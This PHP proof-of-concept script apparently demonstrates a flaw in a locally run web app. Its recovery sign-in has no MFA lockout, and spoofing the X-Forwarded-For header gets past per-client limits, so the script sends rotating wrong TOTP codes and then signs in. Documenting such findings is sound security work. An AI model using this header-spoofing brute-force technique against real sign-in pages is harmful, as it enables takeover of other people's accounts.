<?php
// Recovery sign-in: wrong TOTP codes with the right password, 4 per client address (X-Forwarded-For through a trusted proxy),
// then the right code. The database sign-in locks the account after 5 wrong codes; this one has no MFA counter.
$base = 'http://127.0.0.1:18500/admin.php';
$secret = trim(file_get_contents(__DIR__ . '/../out/r72owner.totp'));
require __DIR__ . '/../tree/src/Totp.php';
function attempt(string $base, string $ip, string $code): int {
    $jar = tempnam(getenv('TMPDIR') ?: sys_get_temp_dir(), 'jar');
    $ch = curl_init($base); curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_COOKIEJAR => $jar, CURLOPT_COOKIEFILE => $jar, CURLOPT_HTTPHEADER => ["X-Forwarded-For: $ip"]]);
    $html = curl_exec($ch); preg_match('/name="csrf_token" value="([^"]+)"/', $html, $m);
    curl_setopt_array($ch, [CURLOPT_POST => true, CURLOPT_POSTFIELDS => http_build_query(['csrf_token' => $m[1] ?? '', 'admin_login' => 1,
        'admin_username' => 'r72owner', 'admin_password' => 'R72-owner-password', 'admin_mfa' => $code])]);
    curl_exec($ch); $status = curl_getinfo($ch, CURLINFO_RESPONSE_CODE); curl_close($ch); @unlink($jar);
    return $status;
}
$wrong = 0; $statuses = [];
for ($i = 0; $i < 40; $i++) {
    $code = str_pad((string)random_int(0, 999999), 6, '0', STR_PAD_LEFT);
    if ($code === Totp::code($secret)) continue;
    $statuses[attempt($base, '203.0.113.' . (10 + intdiv($i, 4)), $code)][] = 1; $wrong++;
}
foreach ($statuses as $s => $n) echo "wrong-code attempts answered $s: " . count($n) . "\n";
echo "then the right code from a new address: " . attempt($base, '203.0.113.200', Totp::code($secret)) . " (302 = signed in)\n";
